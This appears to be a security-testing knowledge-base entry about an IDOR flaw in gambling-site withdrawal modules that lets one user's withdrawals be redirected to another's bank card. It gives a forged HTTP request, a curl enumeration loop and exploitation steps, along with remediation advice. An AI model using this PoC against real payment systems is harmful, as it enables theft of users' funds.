---
title: Withdrawal Bank Card IDOR Replacement (Redirecting Others' Withdrawals to Your Own Card)
cve: None (business logic)
severity: critical
cvss: 9.3
product: In-house withdrawal module (gambling white-label package)
versions: Any
ports: 80, 443
keywords: withdrawal, bank card, IDOR, replacement, funds, withdraw
entry: /api/withdraw/apply's bankId / cardNo / memberId
verified: false
sources: Compiled from public sources (business logic, no CVE)
---

## Fingerprint

```
POST /api/withdraw/apply  {"amount":100,"bankId":12}
GET  /api/bank/list       → my bank cards
```

## Prerequisites

- Regular member; able to capture the withdrawal request.

## PoC

```http
### 1) Change bankId to point to another user's card
POST /api/withdraw/apply HTTP/1.1
Authorization: Bearer <token>

{"amount":10,"bankId":<enumerated value>,"cardNo":"<own card>","memberId":<other user's uid>}
```

```bash
# 2) Enumerate and check the response to see if it is accepted (read-only determination)
for b in $(seq 1 30); do
  r=$(curl -s -X POST https://target/api/withdraw/apply -H "Authorization: Bearer <t>" \
      -H 'Content-Type: application/json' -d "{\"amount\":1,\"bankId\":$b}")
  echo "$b → $(echo $r | head -c 80)"
done
# Determination: response contains "card ending xxxx" and it is not your own card = hit
```

## Exploitation Steps

1. First bind one of your own cards as a baseline;
2. Modify bankId/memberId and submit a 1-unit withdrawal, then check the recipient card's last digits in the response;
3. If another user's card is shown → funds can be hijacked (critical);
4. Evidence: one request + the card's last digits in the response (masked).

## Remediation and Mitigation

- Withdrawals should only draw from the bank card table owned by the token's identity; validate that bankId belongs to the user;
- Require secondary verification (SMS/2FA) plus a cooling-off period for both withdrawal requests and bank card rebinding.

## References

- OWASP WSTG-BUSL-01; CWE-639.
